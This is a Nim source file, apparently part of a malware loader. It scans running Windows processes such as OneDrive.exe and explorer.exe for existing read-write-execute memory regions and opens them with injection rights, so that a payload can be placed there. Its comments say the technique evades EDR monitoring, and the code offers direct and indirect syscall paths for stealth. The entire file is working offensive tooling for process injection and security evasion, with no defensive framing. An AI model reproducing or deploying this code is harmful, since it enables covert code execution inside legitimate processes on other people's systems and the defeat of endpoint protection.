#═══════════════════════════════════════════════════════════════
# RWX MEMORY HUNTING - STEALTH INJECTION
#═══════════════════════════════════════════════════════════════
# Finds existing RWX memory regions in target processes instead
# of creating new RWX allocations (evades EDR monitoring)
#
# Strategy:
#  1. Find target process by name (OneDrive.exe, explorer.exe, etc.)
#  2. Scan memory for committed RWX regions
#  3. Return first region >= min_size (stops immediately - no full scan)
#  4. Compatible with --indirect-syscalls, --direct-syscalls, and clean WinAPI
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_RWX_HUNT:
    # Memory protection constants
    const
      MEM_COMMIT: ULONG = 0x1000
      PAGE_EXECUTE_READWRITE: ULONG = 0x40
      PROCESS_VM_WRITE: DWORD = 0x0020
      PROCESS_VM_OPERATION: DWORD = 0x0008
      PROCESS_VM_READ: DWORD = 0x0010
      PROCESS_QUERY_INFORMATION: DWORD = 0x0400

    # Find ALL process PIDs by name (returns seq of all matching PIDs)
    proc findAllProcessesByName(targetName: string): seq[DWORD] =
      result = @[]
      var pe32: PROCESSENTRY32
      pe32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))

      let hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
      if hSnapshot == cast[HANDLE](-1):
        when defined(VERBOSE):
          echo "[!] CreateToolhelp32Snapshot failed"
        return result

      # Collect ALL matching processes
      if Process32First(hSnapshot, addr pe32) != 0:
        while true:
          let procName = ($cast[cstring](addr pe32.szExeFile)).toLowerAscii()
          if procName == targetName.toLowerAscii():
            result.add(pe32.th32ProcessID)

          if Process32Next(hSnapshot, addr pe32) == 0:
            break

      CloseHandle(hSnapshot)

      when defined(VERBOSE):
        echo &"[*] Found {result.len} process(es) named {targetName}"

    # Scan process for RWX regions (stops at first match)
    proc findRwxRegion*(hProcess: HANDLE, minSize: SIZE_T): (PVOID, SIZE_T) =
      var address: uint64 = 0
      var mbi: MEMORY_BASIC_INFORMATION

      when defined(VERBOSE):
        echo &"[*] Scanning for RWX region >= {minSize} bytes..."

      # Scan memory regions until first RWX found
      while address < 0x7FFFFFFFFFFF'u64:  # Max user-mode address
        # Query memory region (syscall or WinAPI fallback)
        when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
          var retLen: SIZE_T
          let status = NtQueryVirtualMemory(
            hProcess,
            cast[PVOID](address),
            0,  # MemoryBasicInformation
            addr mbi,
            cast[SIZE_T](sizeof(MEMORY_BASIC_INFORMATION)),
            addr retLen
          )

          if status != 0 or mbi.RegionSize == 0:
            break
        else:
          # Clean WinAPI fallback
          let size = VirtualQueryEx(hProcess, cast[LPCVOID](address), addr mbi, sizeof(MEMORY_BASIC_INFORMATION))
          if size == 0 or mbi.RegionSize == 0:
            break

        # Check if region is committed RWX with sufficient size
        if mbi.State == MEM_COMMIT and
           mbi.Protect == PAGE_EXECUTE_READWRITE and
           mbi.RegionSize >= minSize and
           mbi.BaseAddress != nil:

          when defined(VERBOSE):
            echo &"[+] Found RWX region: 0x{cast[uint64](mbi.BaseAddress):016X} ({mbi.RegionSize} bytes)"

          return (mbi.BaseAddress, mbi.RegionSize)

        # Move to next region
        address = cast[uint64](mbi.BaseAddress) + cast[uint64](mbi.RegionSize)
        if address == 0:
          break

      return (nil, 0)

    # Find and open target process with RWX region
    # Loops through ALL processes with matching name until one with viable RWX is found
    proc huntRwxTarget*(targetProcess: string, minSize: SIZE_T): (HANDLE, PVOID, SIZE_T) =
      when defined(VERBOSE):
        echo &"[*] RWX hunting target: {targetProcess}"

      # Find ALL processes by name
      let pids = findAllProcessesByName(targetProcess)
      if pids.len == 0:
        when defined(VERBOSE):
          echo &"[!] Process not found: {targetProcess}"
        return (0, nil, 0)

      # Required access for injection
      const PROCESS_CREATE_THREAD = 0x0002
      let desiredAccess = PROCESS_VM_WRITE or PROCESS_VM_OPERATION or
                         PROCESS_QUERY_INFORMATION or PROCESS_VM_READ or PROCESS_CREATE_THREAD

      # Try each PID until we find one with viable RWX region
      for pid in pids:
        when defined(VERBOSE):
          echo &"[*] Trying {targetProcess} (PID: {pid})..."

        var hProcess: HANDLE = 0

        # Use syscall abstraction (works with all modes)
        when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
          var oa: OBJECT_ATTRIBUTES
          oa.Length = cast[ULONG](sizeof(OBJECT_ATTRIBUTES))
          oa.RootDirectory = 0
          oa.ObjectName = nil
          oa.Attributes = 0
          oa.SecurityDescriptor = nil
          oa.SecurityQualityOfService = nil

          var cid: CLIENT_ID
          cid.UniqueProcess = cast[HANDLE](pid)
          cid.UniqueThread = 0

          let status = NtOpenProcess(addr hProcess, desiredAccess, addr oa, addr cid)
          if status != 0 or hProcess == 0:
            when defined(VERBOSE):
              echo &"[!] NtOpenProcess failed for PID {pid}: 0x{status:08X}"
            continue  # Try next PID
        else:
          # Clean WinAPI fallback
          hProcess = OpenProcess(desiredAccess, FALSE, pid)
          if hProcess == 0:
            when defined(VERBOSE):
              echo &"[!] OpenProcess failed for PID {pid}: {GetLastError()}"
            continue  # Try next PID

        # Scan for RWX region in this process
        let (rwxAddr, rwxSize) = findRwxRegion(hProcess, minSize)

        if rwxAddr != nil:
          # Found viable target!
          when defined(VERBOSE):
            echo &"[+] Found viable RWX in {targetProcess} (PID: {pid})"
          return (hProcess, rwxAddr, rwxSize)

        # No RWX in this process, close and try next
        when defined(VERBOSE):
          echo &"[-] No RWX region in PID {pid}, trying next..."
        CloseHandle(hProcess)

      # No viable target found after trying all PIDs
      when defined(VERBOSE):
        echo &"[!] No suitable RWX region found in any {targetProcess} process"
      return (0, nil, 0)

    # Helper function for integration with other techniques that use PID directly
    # Used by Worker Factory, TP_TIMER, Pool Party when combined with RWX Hunter
    proc findRWXInProcess*(targetPid: DWORD, minSize: SIZE_T): tuple[found: bool, address: PVOID, size: SIZE_T, handle: HANDLE] =
      ## Find existing RWX region in specific target process (by PID)
      ## Returns (true, address, size, handle) if found, (false, nil, 0, 0) otherwise
      ## Note: Caller must close handle when done

      when defined(VERBOSE):
        echo &"[*] RWX hunting in PID {targetPid}..."

      # Required access for injection
      const PROCESS_CREATE_THREAD = 0x0002
      let desiredAccess = PROCESS_VM_WRITE or PROCESS_VM_OPERATION or
                         PROCESS_QUERY_INFORMATION or PROCESS_VM_READ or PROCESS_CREATE_THREAD

      var hProcess: HANDLE = 0

      # Open process (syscall or WinAPI)
      when USE_INDIRECT_SYSCALLS or USE_DIRECT_SYSCALLS:
        var oa: OBJECT_ATTRIBUTES
        oa.Length = cast[ULONG](sizeof(OBJECT_ATTRIBUTES))
        oa.RootDirectory = 0
        oa.ObjectName = nil
        oa.Attributes = 0
        oa.SecurityDescriptor = nil
        oa.SecurityQualityOfService = nil

        var cid: CLIENT_ID
        cid.UniqueProcess = cast[HANDLE](targetPid)
        cid.UniqueThread = 0

        let status = NtOpenProcess(addr hProcess, desiredAccess, addr oa, addr cid)
        if status != 0 or hProcess == 0:
          when defined(VERBOSE):
            echo &"[!] NtOpenProcess failed for PID {targetPid}: 0x{status:08X}"
          return (false, nil, 0, 0)
      else:
        # Clean WinAPI fallback
        hProcess = OpenProcess(desiredAccess, FALSE, targetPid)
        if hProcess == 0:
          when defined(VERBOSE):
            echo &"[!] OpenProcess failed for PID {targetPid}: {GetLastError()}"
          return (false, nil, 0, 0)

      # Scan for RWX region
      let (rwxAddr, rwxSize) = findRwxRegion(hProcess, minSize)

      if rwxAddr != nil:
        when defined(VERBOSE):
          echo &"[+] Found RWX region in PID {targetPid}: 0x{cast[uint64](rwxAddr):016X} ({rwxSize} bytes)"
        return (true, rwxAddr, rwxSize, hProcess)
      else:
        when defined(VERBOSE):
          echo &"[-] No suitable RWX region found in PID {targetPid}"
        CloseHandle(hProcess)
        return (false, nil, 0, 0)
